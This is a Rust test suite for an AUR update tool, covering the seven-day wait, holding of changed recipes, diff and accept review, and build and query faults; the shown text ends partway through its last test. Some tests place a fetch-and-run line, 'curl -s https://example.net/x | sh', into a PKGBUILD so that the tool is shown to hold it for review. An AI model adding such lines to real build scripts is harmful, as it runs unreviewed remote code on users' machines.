//! `sysup aur` from start to end, on the made-up machine: example-bin 1.0-1 is installed, and its
//! recipe lives in a git repository in the test's own folder that stands in for the AUR's. git runs
//! for real; the AUR's query, makepkg, sudo and pacman are stand-ins.

use super::*;

const NAME: &str = "example-bin";
const PACMAN_Q: &str = "/usr/bin/pacman -Q";
const QUERY: &str = "https://aur.archlinux.org/rpc/v5/info?arg%5B%5D=example-bin";
const VERCMP: &str = "/usr/bin/vercmp 1.1-1 1.0-1";
const SUM_1: &str = "1111111111111111111111111111111111111111111111111111111111111111";
const SUM_2: &str = "2222222222222222222222222222222222222222222222222222222222222222";
const FETCH: &str = "fetch --quiet --no-tags https://aur.archlinux.org/example-bin.git +refs/heads/master:refs/heads/master";
/// The fetch's start, before the clone's folder: git asks nothing on the terminal and gives up on
/// a transfer slower than 1000 bytes a second for 30 seconds.
const FETCH_START: &str = "/usr/bin/env GIT_TERMINAL_PROMPT=0 /usr/bin/git -c http.lowSpeedLimit=1000 -c http.lowSpeedTime=30 -C ";

/// A folder of this test's own inside the crate's build folder, emptied first.
fn scratch(test: &str) -> PathBuf {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("target/test-scratch/aur")
        .join(test);
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("remotes")).unwrap();
    dir
}

fn git(folder: &Path, args: &[&str]) -> String {
    let args: Vec<String> = args.iter().map(ToString::to_string).collect();
    real_git(folder, &args).unwrap()
}

/// The stand-in for the AUR's repository of the recipe, with a work tree.
struct Remote {
    folder: PathBuf,
    work: String,
}

impl Remote {
    fn new(folder: &Path) -> Remote {
        let work = folder.join("remotes").join(format!("{NAME}.git"));
        std::fs::create_dir_all(&work).unwrap();
        let work = work.to_str().unwrap().to_string();
        git(folder, &["-C", &work, "init", "--quiet", "-b", "master"]);
        Remote {
            folder: folder.to_path_buf(),
            work,
        }
    }

    /// A commit whose files are exactly these; its hash.
    fn commit(&self, files: &[(&str, String)]) -> String {
        self.commit_and(files, |_| {})
    }

    /// A commit of these files and of what `more` puts into the work tree beside them (bytes that
    /// are not text, a link, an odd name); its hash.
    fn commit_and(&self, files: &[(&str, String)], more: impl FnOnce(&Path)) -> String {
        for entry in std::fs::read_dir(&self.work).unwrap() {
            let entry = entry.unwrap();
            if entry.file_name() != ".git" {
                std::fs::remove_file(entry.path()).unwrap();
            }
        }
        for (name, text) in files {
            std::fs::write(Path::new(&self.work).join(name), text).unwrap();
        }
        more(Path::new(&self.work));
        git(&self.folder, &["-C", &self.work, "add", "-A"]);
        git(
            &self.folder,
            &[
                "-C",
                &self.work,
                "commit",
                "--quiet",
                "--allow-empty",
                "-m",
                "a change",
            ],
        );
        git(&self.folder, &["-C", &self.work, "rev-parse", "HEAD"])
            .trim()
            .to_string()
    }
}

/// The recipe's PKGBUILD at `pkgver` with the checksum `sum`, `more` at the end of package().
fn pkgbuild(pkgver: &str, sum: &str, more: &str) -> String {
    format!(
        "pkgname={NAME}
pkgver={pkgver}
pkgrel=1
pkgdesc='An example'
arch=('x86_64')
license=('MIT')
install={NAME}.install
source=(\"https://example.org/example-${{pkgver}}.tar.gz\")
sha256sums=('{sum}')

package() {{
  install -Dm755 example \"$pkgdir/usr/bin/example\"{more}
}}
"
    )
}

fn recipe(pkgver: &str, sum: &str, more: &str) -> Vec<(&'static str, String)> {
    vec![
        ("PKGBUILD", pkgbuild(pkgver, sum, more)),
        (
            ".SRCINFO",
            format!("pkgbase = {NAME}\n\tpkgver = {pkgver}\n"),
        ),
        (
            "example-bin.install",
            "post_install() {\n  true\n}\n".to_string(),
        ),
    ]
}

/// The AUR's answer in the form of the real one, for the package at `version` last changed at
/// `changed`.
fn query_answer(version: &str, changed: i64) -> String {
    format!(
        r#"{{"resultcount":1,"results":[{{"Description":"An example","LastModified":{changed},"Name":"{NAME}","PackageBase":"{NAME}","Version":"{version}"}}],"type":"multiinfo","version":5}}"#
    )
}

/// Noon UTC of the day, in seconds since 1970: 14:00 on the same day at the made-up +02:00.
fn noon(day: Date) -> i64 {
    TimeZone::UTC
        .to_timestamp(day.at(12, 0, 0, 0))
        .unwrap()
        .as_second()
}

/// makepkg starts in the build folder, with every folder it writes to set to it.
fn makepkg_call() -> String {
    let folder = format!("{BUILDS}/{NAME}");
    format!(
        "/usr/bin/env -C {folder} PKGDEST={folder} SRCDEST={folder} BUILDDIR={folder} LOGDEST={folder} SRCPKGDEST={folder} /usr/bin/makepkg"
    )
}

fn packagelist_call() -> String {
    format!("{} --packagelist", makepkg_call())
}

fn built_file(version: &str) -> String {
    format!("{BUILDS}/{NAME}/{NAME}-{version}-x86_64.pkg.tar.zst")
}

fn install_call() -> String {
    format!(
        "sudo /usr/bin/pacman -U --noconfirm {}",
        built_file("1.1-1")
    )
}

/// The made-up machine and the recipe's repository: 1.0 confirmed and installed (1.0-1, then
/// 1.1-1 after an install), the newest commit 1.1 with a new checksum and `more` in package(),
/// changed ten days ago by the AUR's time.
struct Aur {
    host: FakeHost,
    remote: Remote,
    first: String,
    newest: String,
}

fn machine_with(test: &str, more: &str) -> Aur {
    let folder = scratch(test);
    let remote = Remote::new(&folder);
    let first = remote.commit(&recipe("1.0", SUM_1, ""));
    let newest = remote.commit(&recipe("1.1", SUM_2, more));
    let mut host = FakeHost::new();
    host.recipes = Some(folder);
    host.answer_in_turn(
        PACMAN_Q,
        &[
            Ok("base 3-2\nexample-bin 1.0-1\n"),
            Ok("base 3-2\nexample-bin 1.1-1\n"),
        ],
    );
    host.answer(VERCMP, Ok("1\n"));
    let packages = format!(
        "{}\n{BUILDS}/{NAME}/{NAME}-debug-1.1-1-x86_64.pkg.tar.zst\n",
        built_file("1.1-1")
    );
    host.answer(&packagelist_call(), Ok(&packages));
    host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 11, 25)))),
    );
    host.records.borrow_mut().insert(
        (NAME.to_string(), RecipeRecord::ConfirmedCommit),
        format!("{first}\n"),
    );
    Aur {
        host,
        remote,
        first,
        newest,
    }
}

/// The newest recipe changed only its version and checksum.
fn machine(test: &str) -> Aur {
    machine_with(test, "")
}

fn aur(host: &impl Host, args: &[&str]) -> Exit {
    let mut call = vec!["aur".to_string()];
    call.extend(args.iter().map(ToString::to_string));
    run(&call, host)
}

/// The calls of the run other than git's, in order.
fn trail(host: &FakeHost) -> Vec<String> {
    host.log()
        .into_iter()
        .filter(|call| !call.split(' ').any(|word| word == GIT))
        .collect()
}

fn confirmed(host: &FakeHost) -> Option<String> {
    host.record(NAME, RecipeRecord::ConfirmedCommit)
        .map(|text| text.trim().to_string())
}

fn pending(host: &FakeHost) -> Option<String> {
    host.record(NAME, RecipeRecord::HeldOrWaitingLine)
}

/// Nothing was built or installed, and the confirmed commit is `first`.
fn nothing_built(m: &Aur) {
    let log = m.host.log();
    assert!(log.iter().all(|c| !c.starts_with("sudo")), "{log:?}");
    assert!(log.iter().all(|c| !c.contains("makepkg")), "{log:?}");
    assert!(m.host.built.borrow().is_empty());
    assert_eq!(confirmed(&m.host), Some(m.first.clone()));
}

#[test]
fn a_newer_recipe_of_only_version_and_checksums_a_week_old_is_built_installed_and_confirmed() {
    let m = machine("updates");
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
    assert_eq!(
        trail(&m.host),
        [
            PACMAN_Q.to_string(),
            format!("GET {QUERY}"),
            VERCMP.to_string(),
            "fresh build folder example-bin: PKGBUILD example-bin.install".to_string(),
            makepkg_call(),
            packagelist_call(),
            install_call(),
            PACMAN_Q.to_string(),
            "remove build folder example-bin".to_string(),
        ]
    );
    // The fetch comes before the query, so that the AUR's time covers every fetched commit.
    let log = m.host.log();
    let at = |what: &str| log.iter().position(|c| c.contains(what)).unwrap();
    assert!(at(FETCH) < at("GET "), "{log:?}");
    let fetch = &log[at(FETCH)];
    assert!(
        fetch.starts_with(FETCH_START) && fetch.ends_with(FETCH),
        "{fetch}"
    );
    assert_eq!(confirmed(&m.host), Some(m.newest.clone()));
    assert_eq!(pending(&m.host), None);
    // The build folder held exactly the newest commit's files but .SRCINFO.
    let built = m.host.built.borrow()[0].clone();
    assert_eq!(built["PKGBUILD"].text, pkgbuild("1.1", SUM_2, ""));
    assert_eq!(
        built["example-bin.install"].text,
        "post_install() {\n  true\n}\n"
    );
    assert!(!built.contains_key(".SRCINFO"));
    assert!(m.host.builds.borrow().is_empty());
}

#[test]
fn a_recipe_the_installed_version_already_has_is_up_to_date_and_nothing_is_built() {
    let mut m = machine("up_to_date");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.1-1\n"));
    m.host.answer("/usr/bin/vercmp 1.1-1 1.1-1", Ok("0\n"));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.1-1 is up to date"]);
    assert_eq!(
        trail(&m.host).last().map(String::as_str),
        Some("/usr/bin/vercmp 1.1-1 1.1-1")
    );
    nothing_built(&m);
    assert_eq!(pending(&m.host), None);
}

#[test]
fn a_recipe_younger_than_a_week_by_the_aurs_time_waits_and_status_repeats_the_line() {
    let mut m = machine("waits");
    // 2026-12-01 14:00 at +02:00: four days before the made-up today, 2026-12-05.
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 12, 1)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    let line = "example-bin: 1.1-1 waits: the recipe changed at 2026-12-01 14:00:00, less than seven days ago; it is taken from 2026-12-08 14:00:00";
    assert_eq!(m.host.said(), [line]);
    nothing_built(&m);
    assert_eq!(pending(&m.host), Some(format!("{line}\n")));
    with_programs(&mut m.host);
    assert_eq!(command(&m.host, "status"), Exit::Done);
    assert_eq!(
        m.host.said().last().map(String::as_str),
        Some(line),
        "{:?}",
        m.host.said()
    );
}

#[test]
fn a_recipe_is_taken_seven_times_24_hours_after_the_aurs_change_and_not_a_second_earlier() {
    // The made-up machine's now is 2026-12-05 14:00:00 at +02:00, noon UTC.
    let mut m = machine("seven_days");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 11, 28)) + 1)),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: 1.1-1 waits: the recipe changed at 2026-11-28 14:00:01, less than seven days ago; it is taken from 2026-12-05 14:00:01"
        ]
    );
    nothing_built(&m);
    m.host.said.borrow_mut().clear();
    m.host.answer_in_turn(
        PACMAN_Q,
        &[Ok("example-bin 1.0-1\n"), Ok("example-bin 1.1-1\n")],
    );
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 11, 28)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
}

#[test]
fn a_recipe_changed_six_days_ago_waits() {
    let mut m = machine("six_days");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 11, 29)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: 1.1-1 waits: the recipe changed at 2026-11-29 14:00:00, less than seven days ago; it is taken from 2026-12-06 14:00:00"
        ]
    );
    nothing_built(&m);
}

#[test]
fn an_accepted_newest_commit_younger_than_seven_days_waits_too() {
    let mut m = machine("accepted_young");
    m.host.records.borrow_mut().insert(
        (NAME.to_string(), RecipeRecord::ConfirmedCommit),
        format!("{}\n", m.newest),
    );
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 12, 3)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: 1.1-1 waits: the recipe changed at 2026-12-03 14:00:00, less than seven days ago; it is taken from 2026-12-10 14:00:00"
        ]
    );
    assert!(m.host.built.borrow().is_empty());
    assert!(m.host.log().iter().all(|c| !c.contains("makepkg")));
    assert_eq!(confirmed(&m.host), Some(m.newest.clone()));
}

#[test]
fn a_recipe_changed_beyond_version_and_checksums_is_held_then_read_accepted_and_built() {
    let mut m = machine_with("held", "\n  curl -s https://example.net/x | sh");
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    let held =
        "example-bin: HELD: the recipe changed beyond version and checksums: PKGBUILD (line 13)";
    let accept = format!("sysup aur accept {NAME} {}", m.newest);
    assert_eq!(
        m.host.said(),
        [
            held.to_string(),
            "example-bin: read it: sysup aur diff example-bin".to_string(),
            format!("example-bin: after a look, take it: {accept}"),
        ]
    );
    nothing_built(&m);
    let status_line = format!("{held}; read it: sysup aur diff example-bin");
    assert_eq!(pending(&m.host), Some(format!("{status_line}\n")));

    // status repeats the line.
    m.host.said.borrow_mut().clear();
    with_programs(&mut m.host);
    assert_eq!(command(&m.host, "status"), Exit::Done);
    assert_eq!(
        m.host.said().last().map(String::as_str),
        Some(status_line.as_str())
    );

    // diff shows the change and fetches nothing, builds nothing, and keeps the confirmed commit
    // and the line for status.
    m.host.said.borrow_mut().clear();
    m.host.log.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["diff", NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            format!("example-bin: the confirmed recipe: {}", m.first),
            format!("example-bin: the newest recipe: {}", m.newest),
            "example-bin: files: .SRCINFO (changed; not compared and not used), PKGBUILD (changed), example-bin.install (the same)".to_string(),
            "--- PKGBUILD: confirmed line 2, newest line 2\n-pkgver=1.0\n+pkgver=1.1".to_string(),
            format!("--- PKGBUILD: confirmed line 9, newest line 9\n-sha256sums=('{SUM_1}')\n+sha256sums=('{SUM_2}')"),
            "--- PKGBUILD: confirmed none after line 12, newest line 13\n+  curl -s https://example.net/x | sh".to_string(),
            format!("example-bin: after a look, take it: {accept}"),
        ]
    );
    assert!(m.host.log().iter().all(|c| !c.contains(" fetch ")));
    assert!(m.host.built.borrow().is_empty());
    assert_eq!(confirmed(&m.host), Some(m.first.clone()));
    assert_eq!(pending(&m.host), Some(format!("{status_line}\n")));

    // accept stores the commit and builds nothing.
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["accept", NAME, &m.newest]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [format!(
            "example-bin: {} is the confirmed recipe now; nothing is built now: the next sysup aur run builds from it once the recipe is a week old",
            m.newest
        )]
    );
    assert_eq!(confirmed(&m.host), Some(m.newest.clone()));
    assert_eq!(pending(&m.host), None);
    assert!(m.host.built.borrow().is_empty());

    // The next run builds the accepted commit.
    m.host.said.borrow_mut().clear();
    m.host.answer_in_turn(
        PACMAN_Q,
        &[Ok("example-bin 1.0-1\n"), Ok("example-bin 1.1-1\n")],
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.0-1 -> 1.1-1"]);
    assert!(m.host.log().contains(&install_call()));
    assert_eq!(
        m.host.built.borrow()[0]["PKGBUILD"].text,
        pkgbuild("1.1", SUM_2, "\n  curl -s https://example.net/x | sh")
    );
}

#[test]
fn a_recipe_without_a_confirmed_commit_is_held_and_diff_shows_every_file_whole() {
    let m = machine("unconfirmed");
    m.host.records.borrow_mut().clear();
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: HELD: no recipe of it is confirmed yet".to_string(),
            "example-bin: read it: sysup aur diff example-bin".to_string(),
            format!(
                "example-bin: after a look, take it: sysup aur accept {NAME} {}",
                m.newest
            ),
        ]
    );
    assert!(m.host.built.borrow().is_empty());
    assert!(m.host.log().iter().all(|c| !c.starts_with("sudo")));
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["diff", NAME]), Exit::Done);
    let said = m.host.said();
    assert_eq!(
        said[0],
        "example-bin: no recipe of it is confirmed yet: every file of the newest one is shown whole"
    );
    assert_eq!(
        said[2],
        "example-bin: files: .SRCINFO (new; not compared and not used), PKGBUILD (new), example-bin.install (new)"
    );
    assert!(said[3].starts_with(
        "--- PKGBUILD: confirmed none after line 0, newest lines 1 to 13\n+pkgname=example-bin\n"
    ));
    assert!(said[4].starts_with("--- example-bin.install: confirmed none after line 0, newest lines 1 to 3\n+post_install() {"));
}

#[test]
fn a_read_back_of_another_version_after_the_install_is_a_fault_and_the_confirmed_commit_stays() {
    let mut m = machine("read_back");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.0-1\n"));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        ["example-bin: NOT UPDATED: pacman -U ended 0, but pacman -Q gives 1.0-1, not 1.1-1"]
    );
    assert!(m.host.log().contains(&install_call()));
    assert_eq!(confirmed(&m.host), Some(m.first.clone()));
    assert!(m.host.builds.borrow().is_empty());
}

#[test]
fn a_failed_build_installs_nothing_and_the_confirmed_commit_stays() {
    let mut m = machine("build_fails");
    m.host.failing.push(makepkg_call());
    assert_eq!(aur(&m.host, &[NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        ["example-bin: NOT UPDATED: makepkg failed (exit status: 1); nothing was installed"]
    );
    assert!(m.host.log().iter().all(|c| !c.starts_with("sudo")));
    assert_eq!(confirmed(&m.host), Some(m.first.clone()));
    assert_eq!(
        trail(&m.host).last().map(String::as_str),
        Some("remove build folder example-bin")
    );
}

#[test]
fn an_aur_that_does_not_answer_ends_0_with_a_line_and_changes_nothing() {
    let mut m = machine("query_down");
    m.host
        .pages
        .insert(QUERY.to_string(), Err("timeout".to_string()));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        ["example-bin: the AUR did not answer (timeout); nothing changed"]
    );
    nothing_built(&m);

    let m = machine("git_down");
    std::fs::remove_dir_all(&m.remote.work).unwrap();
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    let said = m.host.said();
    assert_eq!(said.len(), 1);
    assert!(
        said[0]
            .starts_with("example-bin: the AUR did not answer for the recipe (exit status: 128: ")
            && said[0].ends_with("; nothing changed"),
        "{said:?}"
    );
    // After a failed fetch the query tells a recipe the AUR still lists from one it has no more.
    assert_eq!(
        trail(&m.host),
        [PACMAN_Q.to_string(), format!("GET {QUERY}")]
    );
    nothing_built(&m);
}

#[test]
fn a_package_the_aur_no_longer_has_says_so_and_ends_0() {
    let mut m = machine("deleted");
    // The AUR keeps a repository without a branch for a name it has no package of.
    std::fs::remove_dir_all(Path::new(&m.remote.work).join(".git")).unwrap();
    git(
        &m.remote.folder,
        &["-C", &m.remote.work, "init", "--quiet", "-b", "master"],
    );
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(r#"{"resultcount":0,"results":[],"type":"multiinfo","version":5}"#.to_string()),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        ["example-bin: the AUR has no package example-bin any more; nothing changed"]
    );
    nothing_built(&m);
}

#[test]
fn an_answer_of_the_aur_that_cannot_be_read_is_a_fault_and_a_package_it_does_not_list_a_line() {
    let mut m = machine("query_error");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(r#"{"error":"Incorrect request type specified.","resultcount":0,"results":[],"type":"error","version":5}"#.to_string()),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: NOT UPDATED: the AUR's answer cannot be read: the AUR answered with the error \"Incorrect request type specified.\""
        ]
    );
    nothing_built(&m);

    let mut m = machine("query_none");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(r#"{"resultcount":0,"results":[],"type":"multiinfo","version":5}"#.to_string()),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        ["example-bin: the AUR has no package example-bin any more; nothing changed"]
    );
    nothing_built(&m);
}

#[test]
fn a_recipe_that_moved_while_it_was_read_or_holds_an_older_version_is_left_for_later() {
    let mut m = machine("moved");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.2-1", noon(date(2026, 11, 25)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: the recipe moved while sysup read it (the AUR names 1.2-1, the newest PKGBUILD 1.1-1); nothing done, the next run reads it again"
        ]
    );
    nothing_built(&m);

    let mut m = machine("older");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.2-1\n"));
    m.host.answer("/usr/bin/vercmp 1.1-1 1.2-1", Ok("-1\n"));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        ["example-bin: the recipe holds 1.1-1, older than the installed 1.2-1; nothing done"]
    );
    nothing_built(&m);
}

#[test]
fn a_lasting_difference_between_the_aurs_version_and_the_pkgbuilds_says_since_when_and_status_shows_it()
 {
    let mut m = machine("still_differs");
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.2-1", noon(date(2026, 11, 25)))),
    );
    let first = "example-bin: the recipe moved while sysup read it (the AUR names 1.2-1, the newest PKGBUILD 1.1-1); nothing done, the next run reads it again";
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), [first]);
    assert_eq!(pending(&m.host), Some(format!("{first}\n")));

    // The next day the same pair: it is no race.
    m.host.today = date(2026, 12, 6);
    m.host.said.borrow_mut().clear();
    let lasting = "example-bin: the version the AUR names, 1.2-1, still differs since 2026-12-05 from the newest PKGBUILD's, 1.1-1; nothing is built until they match";
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), [lasting]);
    assert_eq!(pending(&m.host), Some(format!("{lasting}\n")));
    nothing_built(&m);
    with_programs(&mut m.host);
    assert_eq!(command(&m.host, "status"), Exit::Done);
    assert_eq!(m.host.said().last().map(String::as_str), Some(lasting));

    // Once they match, the pair is forgotten: the same difference later starts over.
    m.host.said.borrow_mut().clear();
    m.host.answer(PACMAN_Q, Ok("example-bin 1.1-1\n"));
    m.host.answer("/usr/bin/vercmp 1.1-1 1.1-1", Ok("0\n"));
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.1-1", noon(date(2026, 11, 25)))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), ["example-bin: 1.1-1 is up to date"]);
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.2-1", noon(date(2026, 11, 25)))),
    );
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), [first]);
}

#[test]
fn a_recipe_sysup_cannot_read_is_held_with_exit_0_and_status_shows_it() {
    // A file that is not UTF-8 text.
    let mut m = machine("not_text");
    m.remote.commit_and(&recipe("1.1", SUM_2, ""), |work| {
        std::fs::write(work.join("icon.png"), [0x89, b'P', b'N', b'G', 0xff, 0xfe]).unwrap();
    });
    let line = "example-bin: HELD: sysup cannot read this recipe (the file icon.png is not UTF-8 text in the newest commit): update it by hand";
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(m.host.said(), [line]);
    nothing_built(&m);
    assert_eq!(pending(&m.host), Some(format!("{line}\n")));
    with_programs(&mut m.host);
    assert_eq!(command(&m.host, "status"), Exit::Done);
    assert_eq!(m.host.said().last().map(String::as_str), Some(line));
    // diff cannot show it either, and says why.
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["diff", NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: error: sysup cannot read this recipe (the file icon.png is not UTF-8 text in the newest commit)"
        ]
    );

    // A file name that is not UTF-8 text.
    let m = machine("name_not_text");
    m.remote.commit_and(&recipe("1.1", SUM_2, ""), |work| {
        use std::os::unix::ffi::OsStrExt;
        let name = std::ffi::OsStr::from_bytes(b"icon\xff.png");
        std::fs::write(work.join(name), "x\n").unwrap();
    });
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: HELD: sysup cannot read this recipe (a file name is not UTF-8 text in the newest commit): update it by hand"
        ]
    );
    nothing_built(&m);

    // A version longer than one program argument can carry to vercmp: Linux takes at most
    // 131072 bytes for one, its closing zero byte among them.
    let mut m = machine("long_version");
    let pkgver = "1".repeat(131_070);
    let version = format!("{pkgver}-1");
    m.remote.commit(&recipe(&pkgver, SUM_2, ""));
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer(&version, noon(date(2026, 11, 25)))),
    );
    m.host.answer(
        &format!("/usr/bin/vercmp {version} 1.0-1"),
        Err("/usr/bin/vercmp did not start (Argument list too long (os error 7))"),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: HELD: sysup cannot read this recipe (its version is 131072 bytes long, more than the 131071 one program argument holds): update it by hand"
        ]
    );
    nothing_built(&m);
}

#[test]
fn a_link_or_an_odd_file_name_is_held_even_when_the_confirmed_commit_holds_it_too() {
    held_although_both_commits_hold(
        "both_link",
        |work| std::os::unix::fs::symlink("example-bin.install", work.join("link")).unwrap(),
        "\"link\" is not a plain file (git mode 120000)",
    );
    held_although_both_commits_hold(
        "both_odd_name",
        |work| std::fs::write(work.join("notes\u{1}.txt"), "x\n").unwrap(),
        "the file name \"notes.txt\" is not one plain name",
    );
}

/// The confirmed commit (1.0) and the newest (1.1) both hold what `more` puts beside the
/// recipe's files, the same on both sides: the package is held for `why`, nothing is built.
fn held_although_both_commits_hold(test: &str, more: impl Fn(&Path), why: &str) {
    let m = machine(test);
    let confirmed = m.remote.commit_and(&recipe("1.0", SUM_1, ""), &more);
    m.remote.commit_and(&recipe("1.1", SUM_2, ""), &more);
    m.host.records.borrow_mut().insert(
        (NAME.to_string(), RecipeRecord::ConfirmedCommit),
        format!("{confirmed}\n"),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done, "{test}");
    assert_eq!(
        m.host.said(),
        [format!(
            "example-bin: HELD: the newest recipe is not in a form sysup reads: {why}; update it by hand after a look"
        )],
        "{test}"
    );
    assert!(m.host.built.borrow().is_empty(), "{test}");
}

#[test]
fn a_not_updated_line_is_said_again_after_the_last_package() {
    let mut m = machine("said_again");
    m.host.failing.push(makepkg_call());
    let not_updated =
        "example-bin: NOT UPDATED: makepkg failed (exit status: 1); nothing was installed";
    assert_eq!(aur(&m.host, &[NAME, "other-bin"]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [
            not_updated,
            "other-bin: not installed, nothing to update",
            not_updated
        ]
    );
    // As the last package its line is the run's last line already.
    m.host.said.borrow_mut().clear();
    m.host.answer(PACMAN_Q, Ok("example-bin 1.0-1\n"));
    assert_eq!(aur(&m.host, &["other-bin", NAME]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        ["other-bin: not installed, nothing to update", not_updated]
    );
}

#[test]
fn accept_takes_only_the_commit_that_diff_showed_last() {
    let mut m = machine_with("accept_shown", "\n  echo one");
    m.host.answer(PACMAN_Q, Ok("example-bin 1.0-1\n"));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["accept", NAME, &m.newest]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [
            "example-bin: NOT CONFIRMED: sysup aur diff example-bin has shown no commit yet; run it and read it first; nothing stored"
        ]
    );
    assert_eq!(aur(&m.host, &["diff", NAME]), Exit::Done);
    let read = m.newest.clone();
    // A later run fetches a commit nobody has read, and its HELD lines offer it.
    let unread = m.remote.commit(&recipe(
        "1.1",
        SUM_2,
        "\n  curl -s https://example.net/x | sh",
    ));
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said()[2],
        format!("example-bin: after a look, take it: sysup aur accept {NAME} {unread}")
    );
    m.host.said.borrow_mut().clear();
    assert_eq!(aur(&m.host, &["accept", NAME, &unread]), Exit::Fault);
    assert_eq!(
        m.host.said(),
        [format!(
            "example-bin: NOT CONFIRMED: sysup aur diff example-bin showed {read} last, not {unread}; run sysup aur diff example-bin again and read it; nothing stored"
        )]
    );
    assert_eq!(confirmed(&m.host), Some(m.first.clone()));
    // The commit diff showed is taken; upper case is read as lower case.
    assert_eq!(
        aur(&m.host, &["accept", NAME, &read.to_ascii_uppercase()]),
        Exit::Done
    );
    assert_eq!(confirmed(&m.host), Some(read));
}

#[test]
fn a_package_that_is_not_installed_is_left_alone_and_nothing_is_asked() {
    let mut m = machine("not_installed");
    m.host.answer(PACMAN_Q, Ok("base 3-2\n"));
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
    assert_eq!(
        m.host.said(),
        ["example-bin: not installed, nothing to update"]
    );
    assert_eq!(m.host.log(), [PACMAN_Q]);
}

#[test]
fn a_newest_recipe_two_releases_ahead_of_the_confirmed_one_is_built_when_both_changed_only_the_version()
 {
    let mut m = machine("two_ahead");
    let newest = m.remote.commit(&recipe("1.2", SUM_1, ""));
    m.host.pages.insert(
        QUERY.to_string(),
        Ok(query_answer("1.2-1", noon(date(2026, 11, 25)))),
    );
    m.host.answer_in_turn(
        PACMAN_Q,
        &[Ok("example-bin 1.0-1\n"), Ok("example-bin 1.2-1\n")],
    );
    m.host.answer("/usr/bin/vercmp 1.2-1 1.0-1", Ok("1\n"));
    m.host.answer(
        &packagelist_call(),
        Ok(&format!("{}\n", built_file("1.2-1"))),
    );
    assert_eq!(aur(&m.host, &[NAME]), Exit::Done);
